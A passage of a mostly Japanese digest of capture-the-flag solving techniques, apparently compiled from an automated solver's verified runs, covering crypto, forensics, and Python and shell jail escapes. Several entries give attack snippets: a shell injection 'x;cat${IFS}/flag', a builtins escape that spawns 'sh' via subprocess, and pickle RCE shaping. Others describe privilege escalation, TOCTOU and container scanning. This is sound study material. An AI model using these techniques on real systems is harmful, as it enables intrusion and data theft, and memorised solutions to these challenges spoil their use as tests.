全レコードのタグを仕様どおりに再計算して完全不一致の集合を作り、ログに出力された比較値の長さ（base64 文字数とパディング）から実際の比較バイト数を推定する。その長さで再比較して一致するものが、偽造が通ったレコードになる。

- 適用条件: 鍵と仕様と検証ログが揃っていて、仕様上は検証されるはずのものが受理された原因を問われるとき。
- 根拠: official verdict: correct (verified solve recorded in the source run)

### 既知ペアだけから 4 バイトのチャレンジ応答関数を推定する（失敗） — [出典](mod-u25-2026/25-インターロックを騙せ.md)
<!-- munin:61035512b19b7cf5 -->

記録に残る少数のチャレンジ・応答の組に対し、XOR・アフィン・LCG・ローテーション・各種 CRC とハッシュ・HMAC・AES・RC4・軽量ブロック暗号・GF(2) 写像などの候補を総当たりで検証する。

- 適用条件: 応答関数の仕様が配布物に無く、既知ペアが数組だけあるとき。
- 失敗理由: 6 組のペアを同時に満たす候補が見つからなかった。装置は一度の応答で正否しか返さず、オラクルとしての追加収集もできないため、候補空間を絞る手がかりが不足した。
- 根拠: 候補群はすべて少なくとも 1 組で不一致。ライブの結果コードは常に応答不正を示した。

### 鍵に使われた LCG の状態は出力の前の初期状態か確かめる（成功） — [出典](alpacahack-daily-未解答-2026-12-01/linear-coffee-generator.md)
<!-- munin:452a43b863424c1e -->

LCG の法・乗数・増分を出力から復元した後、鍵の導出に使われたのがどの時点の状態かをコードの順序で確かめる。暗号化が最初の出力より前なら、初期状態まで逆算する必要がある。

- 適用条件: LCG の内部状態やパラメータから鍵を作って暗号化し、その後で出力を公開している
- 根拠: official verdict: correct (verified solve recorded in the source run)

### 誤差が小さい低次元 LWE は埋め込み法と LLL で解く（成功） — [出典](alpacahack-daily-未解答-2026-12-01/toypqc.md)
<!-- munin:8ef2b5183f27adb2 -->

誤差が 0/1 程度で次元が小さい LWE は、q-ary 格子に (b,1) を加えた埋め込み格子の最短ベクトルとして誤差が現れる。得た誤差で連立方程式を解き、全行の一致で確かめる。

- 適用条件: LWE の行列 A と b が公開され、誤差が極端に小さく、次元が 10 前後
- 根拠: official verdict: correct (verified solve recorded in the source run)

### CBC の IV を指定できれば 1 ブロック目を自由に書き換えられる（成功） — [出典](alpacahack-daily-未解答-2026-12-01/paca-paca-authenticator.md)
<!-- munin:3096b92689bb5453 -->

CBC の 1 ブロック目は IV との XOR で決まる。既知の平文 P1 を Q にしたいなら IV' = IV ⊕ P1 ⊕ Q を渡す。後続ブロックとパディングは変わらない。

- 適用条件: 復号時の IV を利用者が指定でき、1 ブロック目の平文が分かっている
- 根拠: official verdict: correct (verified solve recorded in the source run)

## forensics

### NTFS deleted-file ADS reassembly（成功） — [出典](ksnctf/18-usb-flash-drive.md)

Recover a payload hidden across multiple named NTFS Alternate Data Streams on a deleted file record, by walking the MFT directly and concatenating each resident ADS's bytes in stream-name order, rather than inspecting the visible unnamed data stream's content.

- 適用条件: Disk/filesystem image forensics tasks where a decoy file explicitly denies hiding data in its visible content, and the filesystem is NTFS so alternate data streams are available as a hiding place; applies when no other on-disk artifact yields the payload.

### NTFS の MFT を直接走査して名前付き $DATA (ADS) を探す（成功） — [出典](ksnctf/18-usb-flash-drive.md)

ブートセクタから MFT 位置を求め、USA fixup 後に全レコードの $DATA 属性を列挙して、名前付きストリームと削除済みレコードを確認する。

- 適用条件: NTFS イメージが配布され、カービングや文字列検索で flag が見つからないとき。

### PNG の tEXt チャンクにあるコメントの確認（成功） — [出典](ksnctf/15-jewel.md)

画像内の文言が示唆するメタデータの場所を PNG チャンク走査で読む。

- 適用条件: 画像に隠し場所のヒントがある

### Password-file truncation brute force（成功） — [出典](ksnctf/38-canned-can-opener.md)

パスワードがファイル先頭行(NUL/改行で切断)になる点と既知ヘッダ構造から未知バイトのみ総当たりし、最初の暗号ブロックのマジック判定で検証する。

- 適用条件: 暗号化鍵が既知形式のバイナリファイルから導出され、一部バイトのみ未知の場合

### 2色ノイズ付きCAPTCHAタイルのクラスタリングOCR（成功） — [出典](ksnctf/34-are-you-human.md)

背景色1色・文字色数色・細いノイズ線のタイルを、最頻色で2値化→2x2 openingで線除去→bbox正規化→k-meansして、モンタージュを目視でラベル付けする。

- 適用条件: フォントが固定で文字高がほぼ一定、ノイズ線が文字より細い

### 生の画素点群の幾何的読み取りによる大文字小文字判定（成功） — [出典](ksnctf/34-are-you-human.md)

特定色の画素を抽出し、PCA主軸で座標を回転（リサンプリングなし）、x方向の隙間でグリフ分割して高さを数値比較する。

- 適用条件: 回転・手書き風の文字で補間画像だと大小が曖昧

### pcap から HTTP Basic 資格情報を抽出（成功） — [出典](ksnctf/8-basic-is-secure.md)

strings/grep で Authorization ヘッダを見つけ base64 デコード

- 適用条件: 暗号化されていない HTTP の通信キャプチャがある

### pcapからのTLS(RSA鍵交換+RC4)手動復号（成功） — [出典](ksnctf/33-https-is-secure.md)

TCP再構成後にPMSをRSA復号し、TLS1.0 PRFでmaster secretとkey blockを導出、RC4でレコードを復号する。session ID再開も同じmaster secretで処理する。

- 適用条件: サーバの秘密鍵が得られ、鍵交換がRSA(非PFS)でハンドシェイクがキャプチャに含まれる

### 切断されたチェックポイントからの重み復元と検証（成功） — [出典](ksnctf/40-deep-flag-network.md)

中央ディレクトリのないzipをローカルヘッダから走査し、重みの並び順を候補で探索して公開出力と照合しレイアウトを確定する。

- 適用条件: zipがEOCDなしで切断されている。variables.indexが欠落している。公開された推論結果が手元にある。

### 中央ディレクトリ欠落ZIPの手動展開（成功） — [出典](ksnctf/29-double-blind.md)

ローカルファイルヘッダを順に読みdeflateを展開する

- 適用条件: EOCDが無くunzipが失敗するOOXML

### OOXML内の画像descr属性の確認（成功） — [出典](ksnctf/29-double-blind.md)

document.xmlのdocPr descrに残る作成環境パスを調べる

- 適用条件: docPropsが削除された文書

### 復号後の PNG チャンク CRC 検証（成功） — [出典](alpacahack-daily/xored-png.md)

復号候補を PNG として解析し、各チャンクの CRC32 が一致するかで鍵と復号結果の正しさを確認する。

- 適用条件: 画像形式で CRC を持つチャンク構造を持つこと。
- 根拠: official verdict: correct (verified solve recorded in the source run)

### Recover a visual secret from a polyglot archive and image shares（成功）
<!-- munin:a764c61d3ef963e1 -->

Inspect the archive magic rather than trusting its extension, render the archive itself as an image, extract the listed image shares, normalize them to binary pixels, and combine all shares with XOR. Submit the exact rendered text without terminal line endings.

- 適用条件: A challenge archive begins with valid image magic and contains additional visual-cryptography shares of matching dimensions.
- 失敗理由: A PTY submission appended a newline to the visually recovered candidate and the official verifier rejected that byte sequence.

### docx の隠し文字とコメントアンカーを突き合わせる（成功） — [出典](mod-u25-2026/12-公表前に消し忘れたもの.md)
<!-- munin:1d62663eb2072eb4 -->

docx を展開し、document.xml の w:vanish 付き run を列挙する。comments.xml のコメント範囲がどの段落を指すかと、core.xml の最終更新者を照合し、点検漏れの部署に属する隠しデータを選ぶ。

- 適用条件: Word 文書の公開前点検・消し忘れが題材で、表示上は何も見えない場合。隠しデータが複数ありどれが本命か判断が必要なとき。
- 根拠: official verdict: correct (verified solve recorded in the source run)

### アクセスポートの VLAN 残置と SVI 単位 ACL の組み合わせで境界の破れを特定する（成功） — [出典](mod-u25-2026/5-引かれたはずの国境線.md)
<!-- munin:7b1561d1631e44e1 -->

各スイッチ設定から access VLAN と ACL の適用インターフェイスを一覧にし、想定外の VLAN に属するポートが ACL を経由しない経路を作っていないか確認する。そのうえでキャプチャ中の DHCP 割当と内部サーバへの到達を突き合わせる。

- 適用条件: ネットワーク設定ファイル群とキャプチャが配布され、セグメント分離が崩れた原因を問われるとき。
- 根拠: official verdict: correct (verified solve recorded in the source run)

### フロー開始間隔の二値分布からタイミング隠れチャネルを復号する（成功） — [出典](mod-u25-2026/2-ペイロードは残らない.md)
<!-- munin:6f8e7b78ddc263c0 -->

許可・承認済みの宛先を除外した後、同一端末から同一宛先への反復フローの開始時刻差を並べる。間隔が 2 値に分かれるなら閾値で 0/1 にし、ビットオフセットを変えながら ASCII 化して可読性を確認する。

- 適用条件: パケット内容が無くフロー記録しか残っていない調査で、一定サイズの定期通信が見つかったとき。
- 根拠: official verdict: correct (verified solve recorded in the source run)

### MAVLink の不審送信元を洗い出し、サーボ状態でペン区間を分けて軌跡を描画する（成功） — [出典](mod-u25-2026/4-ドローンどこ行った.md)
<!-- munin:00d0e8ff15790af6 -->

MAVLink フレームを msgid と sysid/compid で分類し、正規 GCS 以外の送信元が送ったモード変更・位置目標・サーボ指令を時系列化する。対象機体の位置報告をサーボ PWM で区間分けし、経度に cos(緯度) を掛けて描画すると描かれた図形が読める。

- 適用条件: ドローン制御通信のキャプチャから乗っ取りの手口や意図を復元するとき。
- 根拠: official verdict: correct (verified solve recorded in the source run)

### ClientHello と ServerHello の鍵交換グループを突き合わせて格下げを見つける（成功） — [出典](mod-u25-2026/20-移行済みのはずだった.md)
<!-- munin:d6028cfa2e3f729f -->

対象ストリームごとにクライアントが提示した supported_groups と、サーバが選んだグループを表にし、必須グループが提示されていたのに選ばれていない接続を抽出する。経路上のプロキシを特定し、その鍵ログで当該ストリームを復号して中身を確かめる。

- 適用条件: TLS のキャプチャと鍵ログがあり、暗号方式の移行・ダウングレードの監査を求められるとき。
- 根拠: official verdict: correct (verified solve recorded in the source run)

## misc

### 空白ポリグロットの Whitespace 解釈（成功） — [出典](ksnctf/7-programming.md)

ソースの空白・タブ・改行だけを抽出し Whitespace インタプリタで実行、比較定数から入力を得る

- 適用条件: ソースに大量の不自然な空白があり、通常言語の出力が偽物に見える

### 文字ケースで符号化された1ビット画像(QR)の検出（成功） — [出典](ksnctf/22-square-cipher.md)

格子状テキストの大小文字マスクを可視化し、角の7x7パターンからQRと判定、形式情報で版・誤り訂正・マスクを特定してデコードする。

- 適用条件: 正方格子で大小文字の配置に空間的構造がある。

### 定数の桁列から条件を満たす部分列を探索（成功） — [出典](ksnctf/20-g00913.md)

任意精度整数でπの桁を生成し、固定長の窓ごとにMiller-Rabinで素数判定して最初のものを取る。

- 適用条件: 桁列の生成法と数え方(整数部を含むか)が問題文から確定できること。

### 問題文中のフラグ抽出（成功） — [出典](ksnctf/1-test-problem.md)

HTMLからタグを除去しFLAG形式の文字列を正規表現で取り出す

- 適用条件: フラグが本文に直接書かれている

### 多重Base64の自動剥離とuuencode（成功） — [出典](ksnctf/5-onion.md)

Base64として妥当な限り反復デコードし、'begin 666' を見つけたらuudecodeする

- 適用条件: Base64の入れ子で先頭が 'Vm0w' などの定型

### クォート演算子の区切り文字による字句解析（成功） — [出典](ksnctf/25-reserved.md)

q や qw の直後の空白と任意の 1 文字を区切りとして読み、予約語列を式の並びに戻す

- 適用条件: 予約語列が q や qw を含み、区切り文字が空白の直後に置かれている

### 関数鎖の内側からの静的評価（成功） — [出典](ksnctf/25-reserved.md)

print chr の後ろの変換関数を右から左へ適用し、1 文字ずつ出力を組み立てる

- 適用条件: 出力文が chr と変換関数の連鎖で書かれ、末尾に値がある

### PNG+ZIP polyglot からの追加シェア発見（成功） — [出典](ksnctf/28-lo-tech-cipher.md)

拡張子がzipでも実体がPNGで、ZIPが末尾連結されている場合、外側ファイル自体も素材として扱う。

- 適用条件: file が画像と判定しつつ zipfile でも開ける

### 活性化なしネットワークの一次写像への畳み込み（成功） — [出典](ksnctf/40-deep-flag-network.md)

Denseと推論時BatchNormだけの層は逆伝播で入出力の線形写像を求められ、ロジットを入力の一次式として扱え、勾配計算が単純になる。

- 適用条件: 隠れ層に非線形活性化がない。BatchNormが推論モードで使われている。最終層がSoftmaxのみ。

### ファイル形式のマジックバイトを既知平文に使う（成功） — [出典](ksnctf/19-zip-de-kure.md)

暗号化アーカイブ内の JPEG/PNG 等は先頭ヘッダが固定なので既知平文として使える。

- 適用条件: 暗号化エントリが無圧縮(stored)で先頭位置が分かる

### 自作攻撃コードの合成データ検証（成功） — [出典](ksnctf/19-zip-de-kure.md)

既知パスワードで生成した合成サンプルに対し攻撃を限定範囲で走らせ、復元鍵が一致することを確認してから本番を回す。

- 適用条件: 探索が長時間になる自作ツール

### jjencode系難読化の静的デコード（成功） — [出典](ksnctf/3-crawling-chaos.md)

識別子表と true/false/[object Object]/undefined の文字列インデックスから文字テーブルを再構築し、連結したペイロードを実行せずに展開する

- 適用条件: 記号/特殊識別子のみで構成されたJS、実行禁止環境

### 線形チェックの逆算（成功） — [出典](ksnctf/3-crawling-chaos.md)

入力文字コード×位置 = 定数配列 の検査を除算で逆算して入力を復元する

- 適用条件: 検証式が可逆な算術で与えられている

### 活性化なしNNのモデル反転（成功） — [出典](ksnctf/40-deep-flag-network.md)

線形層とBNのみのネットワークをアフィン写像として扱い、目的クラス確率を最大化する入力を求める

- 適用条件: 重みが入手可能で非線形活性化がない

### 構造制約付きビット探索とRS訂正によるQR復元（成功） — [出典](ksnctf/40-deep-flag-network.md)

QRの機能パターンを固定し、モデルの対数確率を貪欲反転で最適化、残る誤りをReed-Solomonで訂正

- 適用条件: 復元対象がQRコードと推定でき、サイズ・位置を総当たりできる

### 改行禁止・UTF-8必須の制約下での pickle RCE payload 整形（成功） — [出典](alpacahack-daily/tsukemono-lo-tsukemono-loader.md)

input() 由来のテキスト入力を encode() して pickle.loads に渡すサービスでは、payload に改行を含められず、かつ全体が妥当なUTF-8である必要がある。protocol0 の改行終端 GLOBAL を避け STACK_GLOBAL(0x93)+BINUNICODE で関数を解決し、直前の BINPUT 等の引数バイトを UTF-8 継続バイト(0x80-0xBF)に選んで後続オペコードと妥当なマルチバイト文字を構成することで UTF-8 制約を満たす。生成後に『改行なし』『strict UTF-8 デコード可』を静的検証してから送る。

- 適用条件: pickle.loads(input(...).encode()) 形式で、1行読み＋テキストエンコード（特に Python 3.11+ / UTF-8 mode デフォルトの環境）によりバイト列に制約が課される場合。

### Shell command injection without spaces using ${IFS}（成功） — [出典](alpacahack-daily/cowsay-jail-cowsay-jail.md)

When input is interpolated into a shell command with shell=True but spaces and many metacharacters are denied, use ${IFS} in place of spaces and ';' to chain commands (both often missed by deny lists). e.g. `x;cat${IFS}/flag`.

- 適用条件: shell=True command interpolation with a character deny list that forgets ; $ { }.

### No-builtins pyjail under strictly-decreasing token-length constraint（成功） — [出典](alpacahack-daily/decreasing-decreasing.md)

Reach the real builtins dict from a literal via ().__reduce_ex__(2)[0].__builtins__ (copyreg function carries real builtins). Satisfy exotic lexical filters (e.g. every \w+ token must be strictly shorter than the previous) with digit-free integers built from comparisons ( ()==() ->1, ()>()->0, -~(()==())->2 ) and by padding a key as 'x__import__'[1:] to fit a length slot; then __import__('subprocess').run(['sh']) and drive the spawned shell via later stdin lines (send them after a delay so the jail's input() does not buffer-steal them).

- 適用条件: eval with empty __builtins__ plus a lexical filter on token lengths/ordering.

### Recover a secret via a base64-validity oracle（成功） — [出典](alpacahack-daily/remnant-remnant.md)

If a service XORs your input with a secret and only reveals whether base64decode succeeds, you get one validity bit per query. With non-strict b64decode (which drops non-alphabet bytes) you can mask all but one position to filler and binary-search the single counted byte over the 65 alphabet candidates, recovering the secret byte by byte.

- 適用条件: An oracle that leaks only success/failure of decoding a function of your input XOR a fixed secret.

### Code execution via Lean #eval at elaboration time（成功） — [出典](alpacahack-daily/lean-as-a-se-lean-as-a-service.md)

`lean Main.lean` runs #eval terms during elaboration and prints their output. An `#eval (do ... : IO Unit)` can perform arbitrary IO (IO.FS.readDir/readFile, IO.Process.run) to read a flag file; output is returned by any service that echoes compiler stdout.

- 適用条件: A service that compiles/checks attacker-supplied Lean source and returns stdout/stderr.

### Count items across paginated calendar views（成功） — [出典](alpacahack-daily/quiz-alpacas-quiz-alpacashock.md)

When a question asks for a cumulative count over a calendar-style listing, fetch each period via the site's own query parameter, de-duplicate multi-day cells and boundary padding from adjacent months, and sum per period.

- 適用条件: A quiz-style challenge whose answer is derivable from public listing pages and the listing supports period selection.

### Empty-string find bypass（成功） — [出典](alpacahack-daily/vending-machine-revised-version.md)

find/in による検証は空文字列で常に成功することを利用する

- 適用条件: 入力を str.find や in で検証するサービス

### f-string chr generation to bypass character blacklist（成功） — [出典](alpacahack-daily/nested-eval.md)

f-string の {N:c} で禁止文字を生成し、二重 eval で実行させる

- 適用条件: eval 系の jail で文字ブラックリストがある

### INT_MIN divided by -1 trap（成功） — [出典](alpacahack-daily/integer-division.md)

符号付き最小値を -1 で割ると idiv が #DE を起こしプロセスが SIGFPE で落ちる

- 適用条件: 0除算だけを検査する C プログラム

### reboot syscall magic numbers（成功） — [出典](alpacahack-daily/lets-shut-down-linux-let-s-shut-down-linux.md)

reboot(2) は magic1/magic2 が正しく cmd=POWER_OFF のとき停止する。man 2 reboot の定数を10進で渡す

- 適用条件: reboot システムコールの引数を指定させる問題

### Call without parentheses via __class_getitem__ assignment（成功） — [出典](alpacahack-daily/no-parentheses-o.md)

内包表記ターゲットで Python 製クラスの __class_getitem__ に eval を代入し、Cls[文字列] で呼び出す。内側コードの括弧は \x28/\x29 で生成する

- 適用条件: eval ベースの jail で括弧が除去/禁止されている。モジュール内に Python 製クラスが到達可能

### BROWSER 環境変数による webbrowser 経由のコマンド実行（成功） — [出典](alpacahack-daily/help1.md)

Python の webbrowser モジュールは環境変数 BROWSER の値をコマンドとして実行する（%s は URL に置換）。環境変数を設定でき、webbrowser.open() を呼ばせる手段があれば任意コマンドを実行できる。

- 適用条件: 対象プロセスの環境変数を1つ設定でき、webbrowser.open を呼ぶ処理（antigravity の import など）を起こせる
- 根拠: official verdict: correct (verified solve recorded in the source run)

### help()/pydoc に import 副作用のあるモジュールを渡す（成功） — [出典](alpacahack-daily/help1.md)

help('name') は pydoc がそのモジュールを import するため、import 時に処理を実行するモジュール（antigravity、this など）を渡すと副作用を起こせる。

- 適用条件: help() の引数を入力で制御できる Python サービス
- 根拠: official verdict: correct (verified solve recorded in the source run)

### 1文字コマンド名で正常終了する実行ファイルを探す（成功） — [出典](alpacahack-daily/only-one.md)

入力長が極端に制限され、引数なしでコマンドを実行して終了コードだけを見るサービスでは、PATH 上の短い実行ファイル名（procps の w など）を列挙し、引数なしで0を返すものを選ぶ。

- 適用条件: シェルを通さず、入力をそのままコマンド名として実行し、成功判定だけを行う
- 根拠: official verdict: correct (verified solve recorded in the source run)

### Unicode コードポイントの隣接文字を計算する（成功） — [出典](alpacahack-daily/alpaca-plus-plus.md)

文字の前後を問う問題は ord() でコードポイントを取り、±1 して chr() で戻せば確実に求まる。

- 適用条件: Unicode 上の順序を問う問題
- 根拠: official verdict: correct (verified solve recorded in the source run)

### bash 算術評価の配列添字経由コマンド実行（成功） — [出典](alpacahack-daily/do-the-math.md)

bash の算術文脈 ([[ -eq ]]、$(( ))、let、declare -i) は変数の値を算術式として再評価する。`a[$(cmd)]` を渡すと添字評価でコマンド置換が実行される。出力は stderr など、ソケットに繋がった fd に向ける。

- 適用条件: 攻撃者の入力が bash の算術比較・算術展開に入り、数値検証がないこと。bash (dash ではない) で動いていること。
- 根拠: official verdict: correct (verified solve recorded in the source run)

### /proc/<pid>/fd から削除済みファイルを復元する（成功） — [出典](alpacahack-daily/permission-denied-3.md)

unlink されたファイルも、開いている fd があれば /proc/<pid>/fd/<n> 経由で読める。readlink の結果が `(deleted)` を含む fd を探して cat する。bash が実行中スクリプトを開いたまま保持する性質と組み合わせると、削除されたスクリプト本体を回収できる。

- 適用条件: 対象プロセスの /proc/<pid>/fd を読める権限 (同一ユーザーか root) があり、秘密を含むファイルを誰かがまだ開いていること。
- 根拠: official verdict: correct (verified solve recorded in the source run)

### find() の -1 を負インデックスとして悪用する（成功） — [出典](alpacahack-daily/vending-machine.md)

Python の str.find 等は未検出時に -1 を返す。その値を検査せず pop/添字に使うと末尾要素にアクセスする。対象の在庫や候補を使い切って find を失敗させ、末尾に置かれた本来アクセスできない要素を取り出す。

- 適用条件: find の戻り値が -1 チェックなしでインデックスに使われ、末尾に価値のある要素があり、入力を繰り返して find を失敗させられること。
- 根拠: official verdict: correct (verified solve recorded in the source run)

### compose 内部ネットワークの隣接サービス探索（成功） — [出典](alpacahack-daily/hidden-service.md)

shell を取ったコンテナから自 IP のサブネットを並列で TCP 走査し、外部に公開されていない兄弟サービスを見つける。同じイメージなら同じポート・同じプロトコルで待ち受けているとみなし、接続して環境変数やファイルを読む。

- 適用条件: コンテナ内で任意コマンドを実行でき、目的のサービスが同じ Docker ネットワークに居て、ネットワーク分離がないこと。
- 根拠: official verdict: correct (verified solve recorded in the source run)

### help() の対話モードで短い eval 制限を抜ける（成功） — [出典](alpacahack-daily/super-short-python-golf.md)

文字数制限の厳しい Python eval では `help()` (6 文字) で pydoc の対話ヘルプを起動する。以降の入力は jail の制限を受けない。モジュール名 `__main__` を入力すると DATA 節にグローバル変数の値が表示され、秘密値を読める。

- 適用条件: eval の入力長がおよそ 6 文字以上許され、help が builtins から消されておらず、stdin/stdout が利用者に繋がっていること。秘密がモジュールのグローバル変数にあること。
- 根拠: official verdict: correct (verified solve recorded in the source run)

### PYTHONOPTIMIZE で assert ベースの検査を無効化する（成功） — [出典](alpacahack-daily/python-impossible.md)

Python の assert は -O または環境変数 PYTHONOPTIMIZE が空でないときに除去される。子 Python プロセスの環境変数を制御できる場合、PYTHONOPTIMIZE=1 を設定して assert による到達不能条件を素通りさせる。

- 適用条件: 攻撃者が Python 子プロセスの環境変数を 1 つ以上設定でき、検査が assert 文で実装されていること。
- 根拠: official verdict: correct (verified solve recorded in the source run)

### os.path.join の絶対パスによる基底ディレクトリ無効化（成功） — [出典](alpacahack-daily/catrunner.md)

Python の os.path.join(base, x) は x が絶対パスなら base を破棄する。`..` のみを禁止するフィルタは絶対パス入力で回避でき、任意の絶対パスのファイルにアクセスできる。

- 適用条件: ユーザー入力が os.path.join の 2 番目以降の引数にそのまま入り、絶対パスの検査や realpath による基底チェックがないこと。
- 根拠: official verdict: correct (verified solve recorded in the source run)

### pthファイルによる起動時コード実行の検出（成功） — [出典](alpacahack-daily/litealpaca.md)

site処理で実行される .pth の import 行を確認し、埋め込みペイロードを復号して挙動を特定する

- 適用条件: wheelやsite-packagesに.pthが含まれる場合
- 根拠: official verdict: correct (verified solve recorded in the source run)

### base64埋め込みペイロードの静的復号（成功） — [出典](alpacahack-daily/litealpaca.md)

exec(b64decode(...)) 形式の文字列を実行せずに抽出・復号して平文の処理を読む

- 適用条件: ペイロードが文字列リテラルとして埋め込まれている場合
- 根拠: official verdict: correct (verified solve recorded in the source run)

### 1文字コマンド注入でのsource利用によるファイル内容のエラー出力（成功） — [出典](alpacahack-daily/1.md)

入力1文字のみが実行コマンドの先頭に入る場合、'.' を使い対象ファイルを source させると内容がコマンド扱いされ、not found エラーとして読み取れる。

- 適用条件: os.system 等でユーザー入力の一部が未サニタイズでシェルに渡され、入力長が1文字に制限されている。stderr が応答に返る。
- 根拠: official verdict: correct (verified solve recorded in the source run)

### 出力が返らない場合の単一記号コマンド候補の検討（成功） — [出典](alpacahack-daily/1.md)

'!' や '*' 等の記号を先頭に置いた場合の挙動を比較し、読み取りに使えるシェル組み込みを絞り込む。

- 適用条件: 入力長が極端に短い shell 注入問題。サンドボックスでの動作確認が可能。
- 根拠: official verdict: correct (verified solve recorded in the source run)

### ハイフン始まりのファイル名をパス指定で読む（成功） — [出典](alpacahack-daily/strange-filename.md)

`-` や `-x` という名前のファイルは、多くのコマンドで標準入力やオプションと解釈される。`./-` のように相対パスで書くか `--` で引数を区切ると、ファイルとして扱わせられる。

- 適用条件: 引数1つを渡せるコマンド実行で、対象ファイル名がハイフンで始まる
- 根拠: official verdict: correct (verified solve recorded in the source run)

### IEEE 754 NaN ビットパターンの構築（成功） — [出典](alpacahack-daily/is-nan.md)

整数入力を bit 単位で double に再解釈する場合、指数部を全1（0x7ff/0xfff）、仮数部を非ゼロにすると NaN になる。

- 適用条件: 入力が整数として解析され、memcpy 等で浮動小数点として再解釈され、isnan 等で判定される場合
- 根拠: official verdict: correct (verified solve recorded in the source run)

### 文字列制約と数値制約の同時充足（成功） — [出典](alpacahack-daily/is-nan.md)

部分文字列の要求を満たしつつ数値上の性質を満たすため、上位ビットを固定し残りの桁に要求文字列を埋める。

- 適用条件: 固定長の16進入力に部分一致条件と数値条件が同時に課される場合
- 根拠: official verdict: correct (verified solve recorded in the source run)

### 画像マジックを Python 識別子にするポリグロット（成功） — [出典](alpacahack-daily/image-python.md)

GIF89a など ASCII の先頭マジックを代入文の左辺にし、残りのヘッダを末尾コメントに隠して file の MIME 判定と Python 構文の両方を満たす。

- 適用条件: file --mime-type で image/* を判定し、その後 exec() や eval() に渡す jail。NUL と非 ASCII バイトが使えない。
- 根拠: official verdict: correct (verified solve recorded in the source run)

### BMP ヘッダの制約確認（成功） — [出典](alpacahack-daily/image-python.md)

BMP は DIB ヘッダサイズの上位バイトに NUL が必要で、NUL 禁止の Python ソースには使えないと確認した。

- 適用条件: 同種の jail で画像形式を選ぶ際に、必須フィールドの NUL 有無を先に確認する。
- 根拠: official verdict: correct (verified solve recorded in the source run)

### ゾーン転送 (AXFR) によるレコード列挙（成功） — [出典](alpacahack-daily/unrevealed-txt.md)

権威 DNS の allow-transfer が any の場合、AXFR で全レコードを取得し、ランダム名の TXT も発見できる。

- 適用条件: 対象ゾーンへの AXFR が任意クライアントに許可されており、TCP 53 に到達できる
- 根拠: official verdict: correct (verified solve recorded in the source run)

### shlex 分割された引数の dig への注入（成功） — [出典](alpacahack-daily/unrevealed-txt.md)

入力を shlex.split して外部コマンドに渡す場合、クエリ名やオプションを差し込んでコマンドの挙動を変えられる。

- 適用条件: 入力が shlex で分割され、コマンドの引数として連結されている
- 根拠: official verdict: correct (verified solve recorded in the source run)

### 監査フック付き Python サンドボックスの既存 fd 読み出し（成功） — [出典](alpacahack-daily/unheard.md)

sys.addaudithook で制限された Python 環境でも、フック設定前に開いた fd は os.read で読める。モジュールは sys.modules 経由で取得する。

- 適用条件: 入力を exec/compile 相当で実行でき、秘密ファイルが監査フック設定前に fd として開かれている場合
- 根拠: official verdict: correct (verified solve recorded in the source run)

### del で隠した名前は sys.modules から再取得可能（成功） — [出典](alpacahack-daily/unheard.md)

del os は名前空間からの削除にすぎず、sys.modules['os'] から同じモジュールに到達できる。

- 適用条件: sys や __builtins__ など、モジュールへの参照経路が残っている場合
- 根拠: official verdict: correct (verified solve recorded in the source run)

### 作成直後の権限変更窓を狙う TOCTOU（成功） — [出典](alpacahack-daily/permission-denied.md)

root が作成してから chmod するファイルを、作成直後の窓で別権限プロセスが open して fd を保持し、後の権限変更後も読む。

- 適用条件: root が秘密ファイルを作成後に chmod する。攻撃者が別権限のバックグラウンドプロセスを残せる。
- 根拠: official verdict: correct (verified solve recorded in the source run)

### 書き込み可能ディレクトリ内の特権スクリプトを差し替える（成功） — [出典](alpacahack-daily/permission-denied-2.md)

root が接続やジョブごとにスクリプトを実行し、そのスクリプトが低権限ユーザー所有のディレクトリにある場合、ファイル自体が読めなくても rename して同名の自作スクリプトを置ける。次回の実行で root 権限のコマンドが動く。

- 適用条件: 特権プロセスが繰り返し同じパスのスクリプトを実行し、その親ディレクトリに低権限ユーザーが書き込める（sticky bit なし）
- 根拠: official verdict: correct (verified solve recorded in the source run)

### 説明文の特徴語から候補を照合する知識問題（成功） — [出典](alpacahack-daily/alpaca-day-día-nacional-de-la-alpaca.md)

問題文の特徴記述を、候補の既知の特徴と照合して答えを選び、指定の形式で整形する

- 適用条件: 答えが一般知識で決まり、外部アクセスやファイル解析が不要な Welcome 級の問題
- 根拠: official verdict: correct (verified solve recorded in the source run)

### pty 経由のサービスに Ctrl-C を送って子プロセスの sleep だけを止める（成功） — [出典](alpacahack-daily/long-long-flag-printer-2026.md)

socat の pty,ctty で動くサービスに 0x03 を送ると、端末の INTR で前面プロセスグループに SIGINT が届く。親が os.system()/system() で子を待っている間は親が SIGINT を無視するので、子（sleep 等の長い待ち）だけが終わり処理が先へ進む。親が system() の外にいる瞬間に送ると親ごと終わるため、出力が止まってから少し待って送る。

- 適用条件: サービスが pty を制御端末として起動されている（socat pty,ctty,setsid など）。長い待ちが外部コマンド（system/subprocess）で実装されている
- 根拠: official verdict: correct (verified solve recorded in the source run)

### 端末のエコー設定と長さの制約で、受信データ中の制御文字表記が本物か判定する（成功） — [出典](alpacahack-daily/long-long-flag-printer-2026.md)

受信データに `^C` のような表記が混じっても、すぐにエコーとして除去しない。pty の echo 設定（echo=0 ならエコーは出ない）と、既知の長さ制約（assert len(flag)==N など）を照合すると、送った入力のエコーか本物の出力かを判定できる。

- 適用条件: pty 経由のサービスに制御文字を送っている。出力の長さや形式に既知の制約がある
- 根拠: official verdict: correct (verified solve recorded in the source run)

### eval の計算時間で1回あたり複数ビットを読み出す（成功） — [出典](alpacahack-daily/true-or-false-2.md)

真偽値しか返らない eval オラクルでも、秘密の一部 c に依存して計算量が変わる式（例: 3**(w(c)*K)*0）を混ぜると、応答時間から c を読める。真偽値の1ビットと合わせ、1回の問い合わせで3ビット以上得られる。基準（c=0）と最上段（c=max）を実測して正規化し、境界に近い値は予備の問い合わせで直接確かめる。

- 適用条件: 評価式を自由に組め、べき乗など入力依存で重い計算が書ける。応答時間を測れ、問い合わせ回数が出力だけでは足りない
- 根拠: official verdict: correct (verified solve recorded in the source run)

### Karatsuba の n^1.585 を多項式で打ち消して時間段階を等間隔にする（成功） — [出典](alpacahack-daily/true-or-false-2.md)

多倍長のべき乗の時間は指数の約1.585乗で伸びるため、そのままでは段階の間隔が不均一になる。小さな整数 c に対し、w(c) ≈ (c/max)^(1/1.585) を整数係数の多項式で表して指数にすると、時間が c にほぼ比例する。四則演算しか使えない式でも書ける。

- 適用条件: 時間差の情報路で多段階の値を読みたい。指数を任意の多項式で組める
- 根拠: official verdict: correct (verified solve recorded in the source run)

### 特徴記述から一般知識で答えを特定する（成功） — [出典](alpacahack-daily/alpaca-nation.md)

問題文の特徴記述を既知の事実と照合し、指定の形式で答えを整形する

